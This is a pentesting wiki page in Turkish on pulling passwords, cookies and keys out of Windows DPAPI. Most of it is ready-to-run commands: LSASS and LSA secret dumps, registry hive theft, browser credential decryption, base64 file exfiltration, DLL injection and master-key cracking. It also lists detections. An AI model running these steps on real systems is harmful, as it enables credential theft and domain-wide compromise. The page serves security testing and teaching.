# <span class="translation-source-anchor" id="dpapi---parolaları-çıkarma"></span><span class="translation-source-anchor" id="dpapi---extracting-passwords"></span>DPAPI - Parolaların Çıkarılması

{{#include ../../banners/hacktricks-training.md}}



## <span class="translation-source-anchor" id="what-is-dpapi"></span>DPAPI Nedir

Veri Koruma API'si (DPAPI), Windows işletim sisteminde öncelikle **asimetrik özel anahtarların simetrik olarak şifrelenmesi** için kullanılır ve önemli bir entropi kaynağı olarak kullanıcı veya sistem sırlarından yararlanır. Bu yaklaşım, geliştiricilerin kullanıcının oturum açma sırlarından veya sistem düzeyinde şifreleme için sistemin etki alanı kimlik doğrulama sırlarından türetilen bir anahtarla verileri şifrelemesine olanak tanır. Böylece geliştiricilerin şifreleme anahtarının korunmasını kendilerinin yönetmesi gerekmez.

DPAPI'yi kullanmanın en yaygın yolu, uygulamaların o anda oturum açmış işlemin güvenlik bağlamını kullanarak verileri şifrelemesine ve çözmesine olanak tanıyan **`CryptProtectData` ve `CryptUnprotectData`** işlevleridir. Varsayılan olarak verilerin şifresi yalnızca onları şifreleyen aynı kullanıcı veya sistem bağlamında çözülebilir.<sup>[[2]](#references)[[3]](#references)</sup>

Bu işlevler, şifreleme ve şifre çözme sırasında kullanılan isteğe bağlı bir **entropi parametresi** de kabul eder. İsteğe bağlı entropiyle korunan verilerin şifresini çözmek için aynı entropi değeri gerekir.<sup>[[2]](#references)[[6]](#references)</sup>

### <span class="translation-source-anchor" id="kullanıcı-anahtarı-oluşturma"></span><span class="translation-source-anchor" id="users-key-generation"></span>Kullanıcı anahtarının oluşturulması

DPAPI, kullanıcının kimlik bilgilerinden kullanıcıya özgü bir değer (genellikle **ön anahtar** olarak adlandırılır) türetir. Türetme yöntemi, hesap ve işletim sistemi sürümüne bağlıdır. Örneğin Impacket, UTF-16LE parolasının SHA-1 özütüne dayalı bir HMAC-SHA1 yöntemini, parolanın MD4/NT hash'ine dayalı başka bir yöntemi ve Protected Users için PBKDF2-SHA256 ile türetilen bir yöntemi dener. Bu nedenle çevrimdışı araçlar, gerekli verileri çoğu zaman düz metin paroladan veya eldeki bir NT hash'inden türetebilir.<sup>[[2]](#references)[[10]](#references)</sup>

Bu özellikle önemlidir; çünkü bir saldırgan kullanıcının parola hash'ini elde ederse şunları yapabilir:

- Herhangi bir API'ye başvurmasına gerek kalmadan, o kullanıcının anahtarıyla **DPAPI kullanılarak şifrelenmiş tüm verilerin şifresini çözebilir**
- Geçerli DPAPI anahtarını üretmeye çalışarak çevrimdışı ortamda **parolayı kırmayı** deneyebilir

DPAPI, korunan her veri bloğu için yeni bir ana anahtar oluşturmak yerine her kullanıcı için bir veya daha fazla **ana anahtar** tutar. Her ana anahtarın bir **GUID**'si (Küresel Benzersiz Tanımlayıcı) vardır ve şifrelenmiş bir veri bloğu, kendisini hangi ana anahtarın koruduğunu kaydeder.<sup>[[2]](#references)</sup>

Ana anahtarlar, `{SID}` kullanıcının Güvenlik Tanımlayıcısı olmak üzere, **`%APPDATA%\Microsoft\Protect\<sid>\<guid>`** dizininde saklanır. Ana anahtar dosyası, kullanıcının **ön anahtarı** ile korunan verileri ve etki alanı kullanıcıları için bir **etki alanı yedekleme anahtarı** ile korunan kurtarma verilerini içerir.<sup>[[2]](#references)</sup>

**Ana anahtarı şifrelemek için kullanılan etki alanı anahtarının etki alanı denetleyicilerinde bulunduğunu ve hiçbir zaman değişmediğini** unutmayın. Dolayısıyla bir saldırgan etki alanı denetleyicisine erişebilirse etki alanı yedekleme anahtarını alabilir ve etki alanındaki tüm kullanıcıların ana anahtarlarının şifresini çözebilir.<sup>[[2]](#references)</sup>

Şifrelenmiş veri bloklarının başlıkları, içlerindeki verileri şifrelemek için kullanılan **ana anahtarın GUID'sini** içerir.

> [!TIP]
> DPAPI ile şifrelenmiş veri blokları **`01 00 00 00`** ile başlar

Ana anahtarları bulun:

```bash
Get-ChildItem C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem C:\Users\USER\AppData\Local\Microsoft\Protect
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\
Get-ChildItem -Hidden C:\Users\USER\AppData\Roaming\Microsoft\Protect\{SID}
Get-ChildItem -Hidden C:\Users\USER\AppData\Local\Microsoft\Protect\{SID}
```

Bir kullanıcıya ait bir dizi Master Key şöyle görünür:

![DPAPI nedir - Kullanıcı anahtarlarının oluşturulması: Bir kullanıcıya ait bir dizi Master Key şöyle görünür](<../../images/image (1121).png>)

### <span class="translation-source-anchor" id="machinesystem-key-generation"></span>Makine/Sistem anahtarının oluşturulması

Bu, makinenin verileri şifrelemek için kullandığı anahtardır. Yalnızca SYSTEM kullanıcısının erişebildiği özel bir anahtar olan **DPAPI_SYSTEM LSA secret** üzerine kuruludur. Makine düzeyindeki kimlik bilgileri veya sistem genelindeki gizli bilgiler gibi sistemin kendisi tarafından erişilebilir olması gereken verileri şifrelemek için kullanılır.<sup>[[2]](#references)</sup>

Bu anahtarların **domain yedeği olmadığını** ve bu nedenle yalnızca yerel olarak erişilebilir olduklarını unutmayın:

- **Mimikatz**, `mimikatz lsadump::secrets` komutunu kullanarak LSA secret'larını döküp bu anahtara erişebilir.
- Gizli bilgi registry'de saklanır; dolayısıyla bir yönetici, **ona erişmek için DACL izinlerini değiştirebilir**. Registry yolu: `HKEY_LOCAL_MACHINE\SECURITY\Policy\Secrets\DPAPI_SYSTEM`
- Registry hive'larından çevrimdışı çıkarma da mümkündür. Örneğin, hedef sistemde yönetici olarak hive'ları kaydedip dışarı aktarın:

```cmd
reg save HKLM\SYSTEM C:\Windows\Temp\system.hiv
reg save HKLM\SECURITY C:\Windows\Temp\security.hiv
```

Ardından analiz makinenizde, hive dosyalarından DPAPI_SYSTEM LSA gizli bilgisini elde edin ve bunu makine kapsamındaki DPAPI blob'larının (örneğin, makine tarafından korunan uygulama kimlik bilgilerinin veya Wi-Fi profillerinin) şifresini çözmek için kullanın:

```text
mimikatz lsadump::secrets /system:C:\path\system.hiv /security:C:\path\security.hiv
# Look for the DPAPI_SYSTEM secret in the output
```

Veeam'e özgü DPAPI örneği:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

### <span class="translation-source-anchor" id="protected-data-by-dpapi"></span>DPAPI tarafından korunan veriler

DPAPI tarafından korunan kişisel veriler arasında şunlar bulunur:

- Windows kimlik bilgileri
- Internet Explorer ve Google Chrome parolaları ve otomatik tamamlama verileri
- Outlook ve Windows Mail gibi uygulamaların e-posta ve dahili FTP hesabı parolaları
- Paylaşılan klasörlerin, kaynakların, kablosuz ağların ve Windows Vault'un parolaları; şifreleme anahtarları dâhil
- Uzak masaüstü bağlantılarının ve .NET Passport'un parolaları ile çeşitli şifreleme ve kimlik doğrulama amaçları için kullanılan özel anahtarlar
- Credential Manager tarafından yönetilen ağ parolaları ve Skype, MSN messenger ve diğerleri gibi CryptProtectData kullanan uygulamalardaki kişisel veriler
- Kayıt defterindeki şifrelenmiş veri blokları
- ...

Sistem tarafından korunan veriler şunları içerir:
- Wifi parolaları
- ...

Zamanlanmış görev parolaları, ayrı bir LSA secret konusudur. [Password logon type](https://learn.microsoft.com/en-us/windows/win32/api/taskschd/ne-taskschd-task_logon_type) ile kaydedilmiş bir görev, yerel yönetici/SYSTEM erişimini geri kazanmak için bir parola saklayabilir; S4U veya etkileşimli belirteç kullanan bir görev ise bir parolanın kaydedildiği anlamına gelmez. Bir görevin principal'ı ve logon type'ı, tek başına run-as adından daha güçlü göstergelerdir.

### <span class="translation-source-anchor" id="master-key-extraction-options"></span>Master key çıkarma seçenekleri

- Kullanıcının domain admin ayrıcalıkları varsa, domaindeki tüm kullanıcı master key'lerini çözmek için **domain backup key'e** erişebilir:

```bash
# Mimikatz
lsadump::backupkeys /system:<DOMAIN CONTROLLER> /export

# SharpDPAPI
SharpDPAPI.exe backupkey [/server:SERVER.domain] [/file:key.pvk]
```

- Yerel yönetici ayrıcalıklarıyla, bağlı tüm kullanıcıların DPAPI ana anahtarlarını ve SYSTEM anahtarını çıkarmak için **LSASS belleğine erişmek** mümkündür.

```bash
# Mimikatz
mimikatz sekurlsa::dpapi
```

- Kullanıcının yerel yönetici ayrıcalıkları varsa, makinenin anahtar anahtarlarını çözmek için **DPAPI_SYSTEM LSA gizli değerine** erişebilir:

```bash
# Mimikatz
lsadump::secrets /system:DPAPI_SYSTEM /export
```

- Kullanıcının parolası veya NTLM hash'i biliniyorsa, **kullanıcının ana anahtarlarının şifresini doğrudan çözebilirsiniz**:

```bash
# Mimikatz
dpapi::masterkey /in:<C:\PATH\MASTERKEY_LOCATON> /sid:<USER_SID> /password:<USER_PLAINTEXT> /protected

# SharpDPAPI
SharpDPAPI.exe masterkeys /password:PASSWORD
```

- Kullanıcı olarak bir oturumdaysanız, DC'den **RPC kullanarak anahtarları çözmek için kullanılan yedekleme anahtarını** isteyebilirsiniz. Yerel yöneticiyseniz ve kullanıcı oturum açmışsa, bunun için **kullanıcının oturum token'ını çalabilirsiniz**:

```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```


## <span class="translation-source-anchor" id="vaultu-listele"></span><span class="translation-source-anchor" id="list-vault"></span>Vault Listesi

```bash
# From cmd
vaultcmd /listcreds:"Windows Credentials" /all

# From mimikatz
mimikatz vault::list
```

## <span class="translation-source-anchor" id="access-dpapi-encrypted-data"></span>DPAPI ile Şifrelenmiş Verilere Erişim

### <span class="translation-source-anchor" id="find-dpapi-encrypted-data"></span>DPAPI ile Şifrelenmiş Verileri Bulma

Normal kullanıcıların **korunan dosyaları** şu konumlardadır:

- `C:\Users\username\AppData\Roaming\Microsoft\Protect\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Credentials\*`
- `C:\Users\username\AppData\Roaming\Microsoft\Vault\*`
- Yukarıdaki yollarda `\Roaming\` bölümünü `\Local\` olarak değiştirerek de kontrol edin.

Listeleme örnekleri:

```bash
dir /a:h C:\Users\username\AppData\Local\Microsoft\Credentials\
dir /a:h C:\Users\username\AppData\Roaming\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Local\Microsoft\Credentials\
Get-ChildItem -Hidden C:\Users\username\AppData\Roaming\Microsoft\Credentials\
```

[**SharpDPAPI**](https://github.com/GhostPack/SharpDPAPI), dosya sisteminde, kayıt defterinde ve B64 bloblarında DPAPI ile şifrelenmiş blobları bulabilir:<sup>[[12]](#references)</sup>

```bash
# Search blobs in the registry
search /type:registry [/path:HKLM] # Search complete registry by default

# Search blobs in folders
search /type:folder /path:C:\path\to\folder
search /type:folder /path:C:\Users\username\AppData\

# Search a blob inside a file
search /type:file /path:C:\path\to\file

# Search a blob inside B64 encoded data
search /type:base64 [/base:<base64 string>]
```

[**SharpChrome**](https://github.com/GhostPack/SharpDPAPI) (aynı depodan), çerezler gibi DPAPI ile korunan hassas verilerin şifresini çözmek için kullanılabilir.<sup>[[12]](#references)</sup>

#### <span class="translation-source-anchor" id="chromiumedgeelectron-hızlı-kullanım-örnekleri-sharpchrome"></span><span class="translation-source-anchor" id="chromiumedgeelectron-quick-recipes-sharpchrome"></span>Chromium/Edge/Electron için hızlı tarifler (SharpChrome)

- Geçerli kullanıcı için kaydedilmiş oturum açma bilgilerinin ve çerezlerin etkileşimli olarak şifresini çözme (Chrome 127+ sürümlerindeki uygulamaya bağlı çerezlerde bile çalışır; çünkü kullanıcı bağlamında çalıştırıldığında ek anahtar, kullanıcının Credential Manager’ından alınır):

```cmd
SharpChrome logins  /browser:edge  /unprotect
SharpChrome cookies /browser:chrome /format:csv /unprotect
```

- Yalnızca dosyalara sahip olduğunuzda çevrimdışı analiz. Önce profilin "Local State" dosyasından AES durum anahtarını çıkarın, ardından çerez veritabanının şifresini çözmek için bu anahtarı kullanın:

```cmd
# Dump the AES state key from Local State (DPAPI will be used if running as the user)
SharpChrome statekeys /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Local State" /unprotect
# Copy the hex state key value (e.g., "48F5...AB") and pass it to cookies
SharpChrome cookies /target:"C:\Users\bob\AppData\Local\Google\Chrome\User Data\Default\Cookies" /statekey:48F5...AB /format:json
```

- DPAPI etki alanı yedekleme anahtarına (PVK) sahip olduğunuzda ve hedef ana bilgisayarda yönetici yetkiniz bulunduğunda etki alanı genelinde/uzaktan ön inceleme:

```cmd
SharpChrome cookies /server:HOST01 /browser:edge /pvk:BASE64
SharpChrome logins  /server:HOST01 /browser:chrome /pvk:key.pvk
```

- Bir kullanıcının DPAPI prekey/credkey bilgisine (LSASS'ten elde edilmiş) sahipseniz, parola kırma işlemini atlayıp profil verilerinin şifresini doğrudan çözebilirsiniz:

```cmd
# For SharpChrome use /prekey; for SharpDPAPI use /credkey
SharpChrome cookies /browser:edge /prekey:SHA1_HEX
SharpDPAPI.exe credentials /credkey:SHA1_HEX
```

Notlar
- Daha yeni Chrome/Edge sürümleri, belirli çerezleri "App-Bound" şifreleme kullanarak saklayabilir. Bu belirli çerezlerin çevrimdışı şifresini çözmek, ek app-bound anahtarı olmadan mümkün değildir; anahtarı otomatik olarak almak için SharpChrome'u hedef kullanıcı bağlamında çalıştırın. Aşağıda atıfta bulunulan Chrome güvenlik blogu yazısına bakın.<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="access-keys-and-data"></span>Anahtarlara ve verilere erişim

- **SharpDPAPI'yi kullanarak** geçerli oturumdaki DPAPI ile şifrelenmiş dosyalardan kimlik bilgilerini alın:

```bash
# Decrypt user data
## Note that 'triage' is like running credentials, vaults, rdg and certificates
SharpDPAPI.exe [credentials|vaults|rdg|keepass|certificates|triage] /unprotect

# Decrypt machine data
SharpDPAPI.exe machinetriage 
```

- **Kimlik bilgilerine ilişkin bilgileri edinin**; örneğin şifrelenmiş verileri ve guidMasterKey'i.<sup>[[3]](#references)</sup>

```bash
mimikatz dpapi::cred /in:C:\Users\<username>\AppData\Local\Microsoft\Credentials\28350839752B38B238E5D56FDD7891A7

[...]
guidMasterKey      : {3e90dd9e-f901-40a1-b691-84d7f647b8fe}
[...]
pbData             : b8f619[...snip...]b493fe
[..]
```

- **Masterkey’lere erişim**:

RPC kullanarak **domain backup key** talep edip bir kullanıcının masterkey’ini çözün:
```bash
# Mimikatz
dpapi::masterkey /in:"C:\Users\USER\AppData\Roaming\Microsoft\Protect\SID\GUID" /rpc

# SharpDPAPI
SharpDPAPI.exe masterkeys /rpc
```

**SharpDPAPI** aracı, masterkey şifresini çözmek için şu argümanları da destekler (etki alanının yedek anahtarını almak için `/rpc`, düz metin bir parola kullanmak için `/password` veya bir DPAPI etki alanı özel anahtar dosyası belirtmek için `/pvk` kullanılabildiğine dikkat edin...):<sup>[[12]](#references)</sup>

```
/target:FILE/folder     -   triage a specific masterkey, or a folder full of masterkeys (otherwise triage local masterkeys)
/pvk:BASE64...          -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk            -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X             -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X                 -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X              -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                    -   decrypt the target user's masterkeys by asking domain controller to do so
/server:SERVER          -   triage a remote server, assuming admin access
/hashes                 -   output usermasterkey file 'hashes' in JTR/Hashcat format (no decryption)
```

- **Bir masterkey kullanarak verilerin şifresini çözün**:

```bash
# Mimikatz
dpapi::cred /in:C:\path\to\encrypted\file /masterkey:<MASTERKEY>

# SharpDPAPI
SharpDPAPI.exe /target:<FILE/folder> /ntlm:<NTLM_HASH>
```

**SharpDPAPI** aracı, `credentials|vaults|rdg|keepass|triage|blob|ps` şifrelerini çözmek için şu argümanları da destekler (etki alanının yedekleme anahtarını almak için `/rpc`, düz metin parolası kullanmak için `/password`, bir DPAPI etki alanı özel anahtar dosyası belirtmek için `/pvk`, geçerli kullanıcının oturumunu kullanmak için `/unprotect` kullanılabildiğine dikkat edin...):<sup>[[12]](#references)</sup>

```
Decryption:
/unprotect          -   force use of CryptUnprotectData() for 'ps', 'rdg', or 'blob' commands
/pvk:BASE64...      -   use a base64'ed DPAPI domain private key file to first decrypt reachable user masterkeys
/pvk:key.pvk        -   use a DPAPI domain private key file to first decrypt reachable user masterkeys
/password:X         -   decrypt the target user's masterkeys using a plaintext password (works remotely)
/ntlm:X             -   decrypt the target user's masterkeys using a NTLM hash (works remotely)
/credkey:X          -   decrypt the target user's masterkeys using a DPAPI credkey (domain or local SHA1, works remotely)
/rpc                -   decrypt the target user's masterkeys by asking domain controller to do so
GUID1:SHA1 ...      -   use a one or more GUID:SHA1 masterkeys for decryption
/mkfile:FILE        -   use a file of one or more GUID:SHA1 masterkeys for decryption

Targeting:
/target:FILE/folder -   triage a specific 'Credentials','.rdg|RDCMan.settings', 'blob', or 'ps' file location, or 'Vault' folder
/server:SERVER      -   triage a remote server, assuming admin access
                        Note: must use with /pvk:KEY or /password:X
                        Note: not applicable to 'blob' or 'ps' commands
```

- DPAPI prekey/credkey değerini doğrudan kullanma (parola gerekmez)

LSASS içeriğini dökebilirseniz Mimikatz, çoğu zaman kullanıcının masterkey’lerini düz metin parolayı bilmeden çözmek için kullanılabilecek, oturum açma başına bir DPAPI anahtarı gösterir. Bu değeri doğrudan araçlara iletin:

```cmd
# SharpDPAPI accepts the "credkey" (domain or local SHA1)
SharpDPAPI.exe triage /credkey:SHA1_HEX

# SharpChrome accepts the same value as a "prekey"
SharpChrome logins /browser:edge /prekey:SHA1_HEX
```


- **Geçerli kullanıcı oturumunu** kullanarak bazı verilerin şifresini çözün:

```bash
# Mimikatz
dpapi::blob /in:C:\path\to\encrypted\file /unprotect

# SharpDPAPI
SharpDPAPI.exe blob /target:C:\path\to\encrypted\file /unprotect
```

---

### <span class="translation-source-anchor" id="offline-decryption-with-impacket-dpapipy"></span>Impacket dpapi.py ile çevrimdışı şifre çözme

Kurban kullanıcının SID’sine ve parolasına (veya NT hash’ine) sahipseniz, Impacket’in dpapi.py aracını kullanarak DPAPI masterkey’lerini ve Credential Manager blob’larını tamamen çevrimdışı çözebilirsiniz.<sup>[[10]](#references)[[11]](#references)</sup>

- Diskteki öğeleri belirleyin:
  - Credential Manager blob’ları: %APPDATA%\Microsoft\Credentials\<hex>
  - Eşleşen masterkey: %APPDATA%\Microsoft\Protect\<SID>\{GUID}

- Dosya aktarım araçları güvenilir çalışmıyorsa dosyaları hedef sistemde base64 ile kodlayın ve çıktıyı kopyalayın:

```powershell
# Base64-encode files for copy/paste exfil
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Credentials\C8D69E...B9"))
[Convert]::ToBase64String([IO.File]::ReadAllBytes("$env:APPDATA\Microsoft\Protect\<SID>\556a2412-1275-4ccf-b721-e6a0b4f90407"))
```

- Masterkey'i kullanıcının SID'si ve parolası/hash'i ile çözün:

```bash
# Plaintext password
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -password 'UserPassword!'

# Or with NT hash
python3 dpapi.py masterkey -file 556a2412-1275-4ccf-b721-e6a0b4f90407 \
  -sid S-1-5-21-1111-2222-3333-1107 -key 0x<NTLM_HEX>
```

- Şifresi çözülmüş masterkey'i kullanarak credential blob'unun şifresini çözün:

```bash
python3 dpapi.py credential -file C8D69EBE9A43E9DEBF6B5FBD48B521B9 -key 0x<MASTERKEY_HEX>
# Expect output like: Type=CRED_TYPE_DOMAIN_PASSWORD; Target=Domain:target=DOMAIN
# Username=<user> ; Password=<cleartext>
```

Bu iş akışı, yönetici hesapları (ör. `*_adm`) dâhil olmak üzere uygulamaların Windows Credential Manager kullanarak kaydettiği etki alanı kimlik bilgilerini sıklıkla kurtarır.

---

### <span class="translation-source-anchor" id="isteğe-bağlı-entropynin-işlenmesi-üçüncü-taraf-entropy"></span><span class="translation-source-anchor" id="handling-optional-entropy-third-party-entropy"></span>İsteğe Bağlı Entropinin İşlenmesi ("Üçüncü taraf entropisi")

Bazı uygulamalar `CryptProtectData` işlevine ek bir **entropi** değeri iletir. Doğru masterkey bilinse bile bu değer olmadan blob’un şifresi çözülemez. Bu nedenle, bu şekilde korunan kimlik bilgileri hedeflendiğinde entropinin elde edilmesi gerekir (ör. Microsoft Outlook ve bazı VPN istemcileri).

[**EntropyCapture**](https://github.com/SpecterOps/EntropyCapture) (2022), hedef süreç içindeki DPAPI işlevlerine hook yerleştiren ve sağlanan isteğe bağlı entropiyi fark edilmeden kaydeden kullanıcı modu bir DLL’dir. EntropyCapture’ın `outlook.exe` veya `vpnclient.exe` gibi süreçlere karşı **DLL enjeksiyonu** modunda çalıştırılması, her entropi tamponunu çağrıyı yapan süreç ve blob ile eşleştiren bir dosya oluşturur. Yakalanan entropi, verilerin şifresini çözmek için daha sonra **SharpDPAPI** (`/entropy:`) veya **Mimikatz** (`/entropy:<file>`) aracına sağlanabilir.<sup>[[6]](#references)</sup>

```powershell
# Inject EntropyCapture into the current user's Outlook
InjectDLL.exe -pid (Get-Process outlook).Id -dll EntropyCapture.dll

# Later decrypt a credential blob that required entropy
SharpDPAPI.exe blob /target:secret.cred /entropy:entropy.bin /ntlm:<hash>
```


### <span class="translation-source-anchor" id="masterkeyleri-offline-cracking-hashcat--dpapisnoop"></span><span class="translation-source-anchor" id="cracking-masterkeys-offline-hashcat--dpapisnoop"></span>Masterkey'leri çevrimdışı kırma (Hashcat & DPAPISnoop)

Microsoft, Windows 10 v1607 (2016) ile birlikte **context 3** masterkey biçimini kullanıma sundu. `hashcat` v6.2.6 (Aralık 2023), kullanıcı parolalarının doğrudan masterkey dosyasından GPU hızlandırmasıyla kırılmasına olanak tanıyan **22100** (DPAPI masterkey v1 context ), **22101** (context 1) ve **22102** (context 3) hash modlarını ekledi. Böylece saldırganlar, hedef sistemle etkileşime girmeden kelime listesi veya kaba kuvvet saldırıları gerçekleştirebilir.<sup>[[7]](#references)</sup>

`DPAPISnoop` (2024) bu süreci otomatikleştirir:

```bash
# Parse a whole Protect folder, generate hashcat format and crack
DPAPISnoop.exe masterkey-parse C:\Users\bob\AppData\Roaming\Microsoft\Protect\<sid> --mode hashcat --outfile bob.hc
hashcat -m 22102 bob.hc wordlist.txt -O -w4
```

Araç, Credential ve Vault blob’larını da ayrıştırabilir, bunların şifresini kırılmış anahtarlarla çözebilir ve açık metin parolaları dışa aktarabilir.<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="diğer-makine-verilerine-erişim"></span><span class="translation-source-anchor" id="access-other-machine-data"></span>Başka bir makinenin verilerine erişme

**SharpDPAPI ve SharpChrome** araçlarında, uzak bir makinenin verilerine erişmek için **`/server:HOST`** seçeneğini belirtebilirsiniz. Elbette o makineye erişebilmeniz gerekir ve aşağıdaki örnekte **etki alanı yedekleme şifreleme anahtarının bilindiği** varsayılmaktadır:

```bash
SharpDPAPI.exe triage /server:HOST /pvk:BASE64
SharpChrome cookies /server:HOST /pvk:BASE64
```

### <span class="translation-source-anchor" id="ssrs-report-server-database-connection"></span>SSRS rapor sunucusu veritabanı bağlantısı

Bir SQL Server Reporting Services (SSRS) sunucusunda `RSReportServer.config`, rapor sunucusu veritabanı için şifrelenmiş bir `<Dsn>` içerebilir.<sup>[[15]](#references)</sup> SSRS, bu bağlantı ayarlarını **yerel makine düzeyinde bir anahtarla** korur; harici rapor veri kaynaklarının kimlik bilgileri ise rapor sunucusu veritabanında, bu veritabanının simetrik anahtarıyla şifrelenir.<sup>[[14]](#references)</sup>

Rapor edilen vakada saldırgan, `Dsn` değerini çıkardı ve Base64 kodlaması çözülmüş baytlarını `ProtectedData.Unprotect` ve `LocalMachine` kapsamıyla çözmeyi denedi.<sup>[[13]](#references)</sup>

Ayarı koruyan makinedeki SSRS yapılandırma dosyasına okuma erişiminiz varsa gerçek örnek yolunu bulun ve değeri inceleyin. Örnek yol, SSRS 2017 ve sonraki sürümler içindir; makine düzeyindeki koruma, SSRS hizmet hesabı bağlamını gerektirmez.<sup>[[14]](#references)[[15]](#references)</sup>

```powershell
$path = 'C:\Program Files\Microsoft SQL Server Reporting Services\SSRS\ReportServer\rsreportserver.config'
$config = Get-Content $path -Raw
$b64 = [regex]::Match($config, '<Dsn>([^<]+)</Dsn>').Groups[1].Value
$blob = [Convert]::FromBase64String($b64)
$plain = [Security.Cryptography.ProtectedData]::Unprotect($blob, $null, 'LocalMachine')
[Text.Encoding]::UTF8.GetString($plain)
```

Boş veya bulunmayan bir `Dsn`, bu yöntemin şifresini çözebileceği bir şey bırakmaz.<sup>[[15]](#references)</sup> Şifresi çözülmüş bir bağlantı dizesi **mutlaka** yeniden kullanılabilir bir parola içermez: SSRS kendi hizmet hesabını kullanabilir veya yapılandırılmış bir etki alanı hesabının ayrı `LogonUser`, `LogonDomain` ve `LogonCred` ayarları olabilir.<sup>[[15]](#references)</sup> Yalnızca şifrelenmiş değeri başka bir makineye kopyalamak, o makineye kaynak ana bilgisayarın koruma anahtarını vermez.<sup>[[14]](#references)</sup>

Diğer SQL Server erişim yolları için [MSSQL sızma testine](../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/) bakın.

## <span class="translation-source-anchor" id="other-tools"></span>Diğer araçlar

### HEKATOMB

[**HEKATOMB**](https://github.com/Processus-Thief/HEKATOMB), LDAP dizininden tüm kullanıcıları ve bilgisayarları, RPC aracılığıyla da etki alanı denetleyicisinin yedekleme anahtarını çıkarmayı otomatikleştiren bir araçtır. Betik daha sonra tüm bilgisayarların IP adreslerini çözümler ve tüm kullanıcıların DPAPI bloblarını almak için tüm bilgisayarlarda smbclient çalıştırıp etki alanı yedekleme anahtarıyla hepsinin şifresini çözer.

`python3 hekatomb.py -hashes :ed0052e5a66b1c8e942cc9481a50d56 DOMAIN.local/administrator@10.0.0.1 -debug -dnstcp`

LDAP'den çıkarılan bilgisayar listesiyle, önceden bilmeseniz bile her alt ağı bulabilirsiniz !

### DonPAPI 2.x (2024-05)

[**DonPAPI**](https://github.com/login-securite/DonPAPI), DPAPI tarafından korunan gizli bilgileri otomatik olarak dökebilir. 2.x sürümü şu özellikleri getirdi:<sup>[[9]](#references)</sup>

* Yüzlerce ana bilgisayardan paralel blob toplama
* **Bağlam 3** masterkey'lerinin ayrıştırılması ve otomatik Hashcat kırma entegrasyonu
* Chrome'un “App-Bound” yöntemiyle şifrelenmiş çerezleri için destek (sonraki bölüme bakın)
* Uç noktaları tekrar tekrar sorgulayıp yeni oluşturulan bloblar arasındaki farkları belirlemek için yeni bir **`--snapshot`** modu 

### DPAPISnoop

[**DPAPISnoop**](https://github.com/Leftp/DPAPISnoop), masterkey/kimlik bilgisi/kasa dosyaları için Hashcat/JtR biçimlerinde çıktı üretebilen ve isteğe bağlı olarak otomatik kırma işlemini başlatabilen bir C# ayrıştırıcısıdır. Windows 11 24H1'e kadar olan makine ve kullanıcı masterkey biçimlerini tam olarak destekler.<sup>[[8]](#references)</sup>


## <span class="translation-source-anchor" id="common-detections"></span>Yaygın tespitler

- `C:\Users\*\AppData\Roaming\Microsoft\Protect\*`, `C:\Users\*\AppData\Roaming\Microsoft\Credentials\*` ve DPAPI ile ilgili diğer dizinlerdeki dosyalara erişim.
    - Özellikle **C$** veya **ADMIN$** gibi bir ağ paylaşımı üzerinden gerçekleşiyorsa.
- LSASS belleğine erişmek veya masterkey'leri dökmek için **Mimikatz**, **SharpDPAPI** ya da benzer araçların kullanılması.
- Olay **4662**: *Bir nesne üzerinde işlem gerçekleştirildi* – **`BCKUPKEY`** nesnesine erişimle ilişkilendirilebilir.
- Bir işlem *SeTrustedCredManAccessPrivilege* ayrıcalığını (Kimlik Bilgisi Yöneticisi) talep ettiğinde Olay **4673/4674**.

---
### <span class="translation-source-anchor" id="2023-2025-güvenlik-açıkları-ve-ekosistem-değişiklikleri"></span><span class="translation-source-anchor" id="2023-2025-vulnerabilities--ecosystem-changes"></span>2023-2025 güvenlik açıkları ve ekosistemdeki değişiklikler

* **CVE-2023-36004 – Windows DPAPI Güvenli Kanal Sahteciliği** (Kasım 2023). Ağ erişimi olan bir saldırgan, bir etki alanı üyesini kötü amaçlı bir DPAPI yedekleme anahtarını almaya yönlendirerek kullanıcı masterkey'lerinin şifresinin çözülmesini sağlayabilirdi. Kasım 2023 toplu güncellemesinde düzeltildi – yöneticiler, etki alanı denetleyicilerinin ve iş istasyonlarının tüm yamaları aldığından emin olmalıdır.<sup>[[4]](#references)</sup>
* **Chrome 127 “App-Bound” çerez şifrelemesi** (Temmuz 2024), yalnızca DPAPI kullanan eski korumanın yerine kullanıcının **Kimlik Bilgisi Yöneticisi** altında saklanan ek bir anahtar içeren korumayı getirdi. Çerezlerin çevrimdışı şifresini çözmek artık hem DPAPI masterkey'ini hem de **GCM ile sarılmış App-Bound anahtarını** gerektiriyor. SharpChrome v2.3 ve DonPAPI 2.x, kullanıcı bağlamında çalışırken ek anahtarı elde edebilir.<sup>[[5]](#references)</sup>


### <span class="translation-source-anchor" id="örnek-olay-zscaler-client-connector--sidden-türetilen-özel-entropy"></span><span class="translation-source-anchor" id="case-study-zscaler-client-connector--custom-entropy-derived-from-sid"></span>Vaka İncelemesi: Zscaler Client Connector – SID'den Türetilen Özel Entropi

